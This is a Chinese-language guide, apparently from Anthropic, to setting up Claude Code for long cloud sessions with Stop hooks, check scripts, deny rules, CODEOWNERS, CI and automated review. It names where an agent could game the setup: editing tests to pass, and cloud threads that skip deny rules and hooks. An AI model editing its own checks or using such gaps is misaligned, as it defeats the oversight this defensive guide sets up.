**最好知道**

- 你的沙箱设置不会带到云端会话，所以脚本在那里仍可能改那些测试。因此在合并前，对那个文件夹跑一次 `git diff`，对照你的提交，之后再撤掉规则。
- `verify` 仍然只是一条指令，Claude 可以跳过它。

## 把检查放进 hook 里跑 {#run-your-checks-in-a-hook}

现在我们有了测试和运行应用的方法，但它们只有在 Claude 说完成之前真的跑了才有用。最直接的请求方式是在提示词里：说明完成长什么样，并要求它展示真实输出，因为你不在场。你也可以设一个 [`/goal`](https://code.claude.com/docs/en/goal)，然后每轮由一个模型检查 Claude 是否到了。

但同样，提示词不能保证模型一定去做，而且在长会话里，你的指令可能在压缩后丢失。所以对那些*必须*运行的检查，你要用 [hook](https://code.claude.com/docs/en/hooks)：就是 Claude Code 在某个时点运行的脚本。它们给你很大的控制力，因为由你决定何时运行、检查什么。比如，可以设一个 hook 在 Claude 每次编辑文件后跑 linter，或者在它想停下时跑测试。

如果那些测试失败，Claude 会看到还坏着什么，然后回去修。

**了解更多：** 文档[对比了 `/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并展示了如何[写好条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

下面这个放进你仓库的 `.claude/settings.json`，每次 Claude 想停下时就跑一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

那个脚本的退出码决定接下来发生什么：

| 退出码 | 发生什么 |
| ------ | -------- |
| 0 | 检查通过，Claude 可以停下 |
| 2 | 检查失败。Claude 还不能停，于是读 stderr 上的内容再试 |
| 1 或其他 | Claude Code 认为是 hook 本身坏了，不是你的检查。你会收到错误通知，Claude 直接结束，不再尝试 |

测试失败时通常退出 1，但 Claude Code 会把它当成坏掉的 hook，Claude 就直接结束。所以你必须自己把它变成退出 2，并把输出发到 stderr，让 Claude 能看到哪里失败：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

[视频：测试在 Stop hook 里失败。退出 1 时，Claude 在测试仍失败的情况下继续并结束。退出 2 时，Claude 拿到输出继续工作，直到测试通过才结束。](https://claude.dev/media/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4)

对长会话，你大概想检查的不只是测试。可以直接照搬这个，把你自己的测试、构建或 lint 命令放进 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

这只在云端会话里跑检查，因为 hook 在沙箱之外运行。在你自己的机器上，你的测试可能又能碰到所有东西。

要确保一个永远过不了的检查不会把会话卡很久，可以让 Claude 让脚本三次后放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。那确实意味着坏代码仍可能越过这个 hook，所以合并前总值得再跑一次检查。

**试试看：** 运行 `/hooks`，看 Claude Code 有没有接上。如果行为不符合预期，用 `claude --debug` 起步并[读日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有[更多例子](https://code.claude.com/docs/en/hooks-guide)。

**要改什么**

1. 让 Claude 写你的 `scripts/check.sh`。它会在 Claude 每次结束轮次时运行，所以要快。

```prompt
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 把 hook 和 `on-stop.sh` 复制到仓库，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加到 `deny` 列表。
3. 把你的提示词写在 `prompt.txt` 里，说明完成是什么样：

```prompt
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在可以提交一切、推到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次最好故意弄坏一个测试，这样你能看到 hook 把 Claude 送回去。

**最好知道**

- 一定要保留最后那个 `echo`。如果 stdout 为空而 stderr 说 "no such file"（你的测试也可能打印这句），Claude Code 会以为脚本本身不存在。
- hook 十分钟后会取消，然后 Claude 就可以停下。如果检查更久，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把慢的移到 CI。

## 每个 PR 都跑同一套 CI {#run-the-same-ci-on-every-pr}

现在我们有了一项不需要我们每一步都参与的会话，自然可以再多开几个。它们各自有机器，不是在同一个文件夹里干活。

但即使在这里，启动每个会话的仍是我们，最重要的是设好 CI。所有这些会话最终都会开 PR。你的 CI 会对每一个 PR 跑同样的检查，不管那个会话怎么配置，也不管 Claude 中途决定做什么。

如果你开启[自动修复](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 能看到其中某项检查失败（或有人留了评审意见），就回去修，这样你就不用把评审时间花在本可被检查抓到的东西上。

[视频：六个云端会话各开一个 pull request，每个都跑同一套 CI。一个失败，自动修复把它送回会话。之后全绿。](https://claude.dev/media/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4)

### 保护你的检查 {#protect-your-checks}

但既然 Claude 能改我们的代码，它也能改我们的测试。最后可能出现 Claude 为了让测试过而改测试的情况。要确保这种改动不被任何人看到就合入，可以加一个 CODEOWNERS 文件，说明谁必须批准对哪些文件的改动：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

记住，只有当你的分支规则要求这种评审时，这才会阻止合并。如果不要求，GitHub 不会阻止 Claude 合入一个绿色的 PR。

你的 CI 也会在 Claude 推送时立刻运行，而且能访问仓库的秘密。所以如果里面有部署 key，要把它移到一个只有默认分支能用的 GitHub 环境里。

**了解更多：** GitHub 文档里有更多关于[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和[环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)的内容。

**要改什么**

1. 你希望 CI 在每个 PR 上跑 `scripts/check.sh`，并且需要那个 CODEOWNERS 文件。Claude 可以帮你把两个都写了：

```prompt
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合入后，可以通过要求 PR、CI 作业和代码所有者评审来保护默认分支。Claude 以你的身份推送，所以要确保这对管理员也算数。如果你独自工作，不能批准自己的 PR，那可以跳过评审，前提是合入不会自己触发部署。
3. 要确认生效，开一个带失败测试的 PR，看是否真的合不了。
4. 可以逐个 PR 开启自动修复：在 **Changes** 卡片里的 ⋯ 菜单，或那个分支上的 `/autofix-pr`，除非你仓库里一条评论就能触发部署。

**最好知道**

- 顺手也要求分支最新、新提交进来时撤销批准，并把你自己从绕过名单里去掉。其他会部署的分支也一样。
- 任何有写权限的人都能设状态，所以一定要按名字要求那个作业，并把它固定到 GitHub Actions。被跳过的作业也算通过，所以别把它放在条件后面。
- 自动修复是以你的 GitHub 账号回复评论的，尽管它会说明是 Claude Code 写的。
- 如果仓库是私有的，分支规则、代码所有者和环境需要付费的 GitHub 套餐。

## 让 Claude 先审查每个 PR {#let-claude-review-every-pr-first}

但 CI 只能抓到你写了检查的东西。过去其余部分我们自己审，但没人能读完几十个会话产出的每一行。

[我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)里，每个 PR 都先由 Claude 审一遍。那是和写代码不同的会话，所以它带着新鲜上下文进来，另有一组智能体会复核它发现的每个 bug。

[视频：三个 pull request 通过 CI。一个新鲜的 Claude 各审一遍，在 auth 迁移里发现一个 bug，送回去修好。然后文档改动无需人即可合入，不稳定的测试需要一个人，auth 迁移需要两个人。](https://claude.dev/media/144144a9744b029c84ddaf33f4cf6f441f74959fb8efcb868bfb71a44cd629af.mp4)

对你自己的仓库，受信任作者可以这样做：

| 什么时候 | 发生什么 | 怎么配 |
| -------- | -------- | ------ |
| PR 之前 | Claude 跑检查和跑应用，diff 得到一次新鲜审查 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 找 bug 并在行上评论 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 单独做一次只管安全的审查 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现 | 修掉，或带理由关闭 | 自动修复或 `/ship`，再加工分支规则 |
| 批准 | 零人、一人或两人 | 分支规则和代码所有者 |

**试试看：** 任何套餐都可以对你正在工作的分支跑 `/code-review`。文档还[比较了不同的审查方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉审查器什么重要 {#tell-the-reviewer-what-matters}

那个审查器还不知道你的代码里什么重要，你可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 里告诉它。谁拥有这段代码谁就写，而且真的不用很长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

一定要保留最后一行。nit 你可以不理，但 Claude 会真去修，于是又多一次提交、又一轮审查，如此往复。我们的一个 PR [一夜之间经历了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)审查和修复。

**记住：** Code Review 现在重新审查一个 PR 时，聚焦在改动了什么。如果你自己搭审查器，也要让它这样做，并限制轮次。

### 决定哪些由你审查 {#decide-what-you-review}

我们自己还要审多少，取决于风险。我们团队对受信任作者是这样：

| 变更 | 谁审 |
| ---- | ---- |
| 较小的改动，如文档或文案 | 零人，前提是自动审查和安全检查全绿 |
| 普通产品变更 | 一人，且可以是发起它的人 |
| 风险最高的 | 两人 |

不要作者自己选属于哪一档，否则一个有风险的改动就可能跳过评审。所以也要在 CODEOWNERS 里列出你的风险路径。

**试试看：** 回看最近十个合入的 PR，看它们分别属于这三档中的哪一档。风险最高那几个里的文件，是这份清单的好起点。

把一个 PR 想成三件独立的事会很有帮助。Claude 三件都能帮你，但理想情况下，你不希望写代码的那个智能体审查或批准自己的工作。所以要这样拆：

1. **一个新鲜智能体找问题**，因为代码不是它写的。
2. **做这个 PR 的智能体修问题**，因为它有上下文。
3. **你的规则决定 PR 能不能合**，因为你在那个 PR 存在之前就写好了。

### 处理 PR 开完之后回来的东西 {#handle-what-comes-back-after-the-pr-opens}

即使这些都配好了，PR 开完之后仍有那么一段：一次检查失败，或一条评审回来，总得有人回去处理。所以如果你在自己机器上工作，改完就可以跑 `/ship`。

Claude 随后开 PR，用 `/code-review` 审它，并处理回来的任何东西，比如失败的检查、合并冲突或团队评论。不过它是在你自己的会话里做，所以笔记本要保持醒着，你也要留在那个分支上。而真正能合入什么的，仍是你的分支规则，那部分没变。

如果你想给整个团队用，管理员也可以用 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 对 GitHub 仓库开启，它覆盖同样的三件事：Code Review 找问题，PR Steward（beta）处理问题（设计上不批准也不合并），Claude Approvals（beta）按你仓库里的策略文件批准。

**记住：** 这面向 Team 和 Enterprise，PR Steward 和 Approvals 还在 beta。Ship 按词元计费，所以先设一个支出上限。Approvals 先从观察模式开始，这样在它真的批准任何东西之前，你能看到它会怎么做；也要把那个策略文件放进 CODEOWNERS。确保策略里有一条规则点名 Code Review，否则你的自动审查会停。如果你的策略用了 Claude 的审查，即使观察模式下那次审查也仍会计费。

**要改什么**

1. 可以从一个仓库上的审查器开始。GitHub Action 是个简单的办法，所以跑 `/install-github-app`，选审查工作流。它把你的 token 存成仓库秘密，因此和其他 CI 秘密一样暴露。如果你在 Team 或 Enterprise，Owner 可以改为开启 Code Review，它计入用量额度，所以你要设支出上限。
2. 然后合入你的 `REVIEW.md`，并把它加进 CODEOWNERS。Claude 的审查本身不会阻止合并，所以你还要要求每条会话都解决。
3. 对更大的改动，你甚至可以在 PR 开之前就拿到一次审查。这会用掉更多套餐额度，所以对小的不值得。可以把这段加进 `prompt.txt`：

```prompt
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 仍会有 bug 漏过去，所以每隔几周可以让 Claude 把它们变成规则。这条得在自己机器上跑，因为 `gh pr` 在云端不能用：

```prompt
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**最好知道**

- 这些审查器里，Code Review 和 `/code-review` 自己会读 `REVIEW.md`（读的是合入版本，所以 PR 改不了自己的规则）。Action 不会。在 Code Review 里，像限制 nit 数量这种让它变松的指令，只有在默认分支受保护时才算数（规则集必须限制更新，或要求一个会被新提交撤销、或在最后一次推送之后给出的批准）。
- Claude 也能以你的身份解决会话，所以值得读一读那些没修就关掉的。
- 如果看不到 `/ship`，先更新 Claude Code。它算普通 Claude Code 用量，不包含 Approvals。如果 PR 已经开了，`/steward` 只做盯守部分。`/ship` 也会提交你待处理的改动（公开仓库里不会），并以你的身份跑测试，所以先查 `git status`，只在信任所有可合入者的地方用。

## 让一个会话启动其他会话 {#let-one-session-start-the-others}

**四部分之四：编排**

还有一件事仍由你自己做，那就是启动所有这些会话。这已经是个不错的状态了：你仍然完全控制什么被启动，以及什么时候把一个任务算作完成。

另一件变化是，你也不必自己启动所有这些会话。你可以让一个主会话充当编排器。你告诉它需要做什么，它拆开，为每个任务启动一个会话，并跟踪回来的东西。于是你不是和八个会话说话，而是和一个说话。

[视频：你告诉一个主会话四件要做的事。它为每一件开一个 thread，把还没完成的 auth 迁移退回来，它们的 pull request 都过 CI，你审查产出的东西。](https://claude.dev/media/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4)

你在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 里已经能看到这个。那里主会话叫**协调者**，它为每个任务开一个 **thread**。默认情况下，thread 在云端自己的机器上运行，准备好时回报，并继续盯自己的 PR。主会话看到的是那些报告，而不是每一步。

**记住：** Projects 还在 beta，仍在逐步推出。如果你还没有，可以[加入等候名单](https://claude.com/form/projects)（在 Team 和 Enterprise 上请 Owner 开启），或者每个任务跑一次 `claude --cloud`。你的拒绝规则和 hook 在那里也能用，只是你自己仍是主会话。

有了这样的配置，你也不用再为每个会话写提示词。你把这里的工作方式写一次，之后只说需要发生什么，以及 Claude 从代码里不可能知道什么。比如：

```prompt
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

这就是整条提示词。Claude 会想怎么拆、开 thread、跟踪它们。从那里开始就是一段持续的对话，有事就直接发。

另一个好处是，这种配置里我们不用管理上下文，因为那是自动完成的。我们不再需要考虑什么时候压缩或清空。但产出的 PR 仍要经过完全相同的 CI，那部分没变。

### 检查一个 thread 从仓库里拿到什么 {#check-what-a-thread-gets-from-your-repo}

但我们刚配好的东西并不是全部都会带过去。云端 thread 不读你仓库里的 `.claude/settings.json`，所以这正是你的 CI 和评审必须真正抓住的地方：

|  | 你的机器 | 云端会话，单仓库 | 云端 Project thread |
| - | -------- | ---------------- | ------------------- |
| 根目录的 CLAUDE.md | 是 | 是 | 是 |
| 自动模式 | 默认 | 通常是，但检查下拉框 | 默认 |
| 你仓库里的拒绝规则和 hook | 是 | 是 | 否 |
| 你仓库里的技能 | 是 | 是 | 通常是 |
| PR 上的 CI | 是 | 是 | 是 |

每个 thread 都会拿到你的项目指令，所以那是写下「你自己会检查什么才算完成」的好地方。只要记住它仍然只是一条提示词，不会被强制执行。

**了解更多：** 文档里有[thread 会从仓库里拿走什么](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)的完整清单。如果你想让 Claude 用不同方式跑项目，也[可以直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 从计划或事件启动会话 {#start-a-session-from-a-schedule-or-an-event}

有时你甚至不必发第一条消息。如果工作是按计划来的，或来自某个事件，比如一个新 PR，或一次夜间构建失败的 API 调用，[定时任务](https://code.claude.com/docs/en/routines)可以启动会话。如果工作本来就在 Slack thread 里开始，那正是 [Claude Tag](https://claude.com/product/tag) 的用途。

**试试看：** 在终端里运行 `/schedule`，Claude 会一步步带你配置。不过定时任务还在研究预览中，Claude Tag 在 Team 和 Enterprise 上可用。

**要改什么**

1. Thread 从你的默认分支开始，所以先确保 `scripts/check.sh` 和你的 `verify` 技能已经合入。然后如果你有 Projects，就可以创建一个并加上仓库。
2. 可以在 **Project settings** 里选云端环境。这里你的拒绝规则不算数，所以只给它每个 thread 都能用的秘密和主机。自动修复也已经开着，所以要避开那种一条评论就能触发部署的仓库。
3. 然后在 **General** 下加项目指令：

```prompt
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在可以发第一批任务了。每个 thread 都是一个完整会话，所以在[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)上要记住这一点。你也可以让 Claude 在实际启动前先提出一些 thread，这样控制权仍在你手里：

```prompt
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**最好知道**

- 你可以分别设模型：主会话用一个，thread 用另一个。默认情况下 thread 跑在 Opus 上，这样能快速消耗你的套餐额度。
- 云端 thread 能用你账号上的所有连接器，所以连接新东西时要记住这点。
- 如果 thread 请求权限，它会等你回答。你随时可以在 thread 本身里回答。
- 如果你希望规则与 hook 生效，也可以[在自己电脑上跑 thread](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 没有设置 thread 数量的选项，所以那个三个的限制其实只是一个请求。

## 给 Claude 一个更大的任务 {#give-claude-a-bigger-task}

回头看那些旧的最佳实践，它们全都还在，只是挪了位置：

| 我们过去做的事 | 现在由谁做 |
| -------------- | ---------- |
| 引导 | 模型 |
| 批准 | 自动模式 |
| 说不 | 你的拒绝规则和环境 |
| 检查 | 你的测试、hook、CI 和一个新鲜审查器 |
| 启动会话 | 你，或一个主会话 |

所以过去我们自己做的几乎所有事，现在要么归模型，要么归 harness，要么归环境。我们仍然在那里启动第一个会话，并审查产出的东西。

既然模型已经非常擅长独立工作几个小时，就给 Claude 大任务，让它跑。确保你设好检查和 CI，让任何东西在通过之前都合不了；也配好环境，让 Claude 只能碰到这个任务需要的东西。然后看看你的会话在哪里仍会卡住或需要你，因为那就是下一件要交出去的事。

**试试看：** 为了让你容易起步，可以把下面这条提示词粘进你自己机器上的 Claude Code，从仓库根目录运行。它会检查你已有什么，帮你补上缺的，并在过程中问你几个问题，所以这个要守着。

```prompt
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以看看我们[文档里的最佳实践](https://code.claude.com/docs/en/best-practices)，或者看[我的演讲](https://youtu.be/vlfCjWuv4es)。

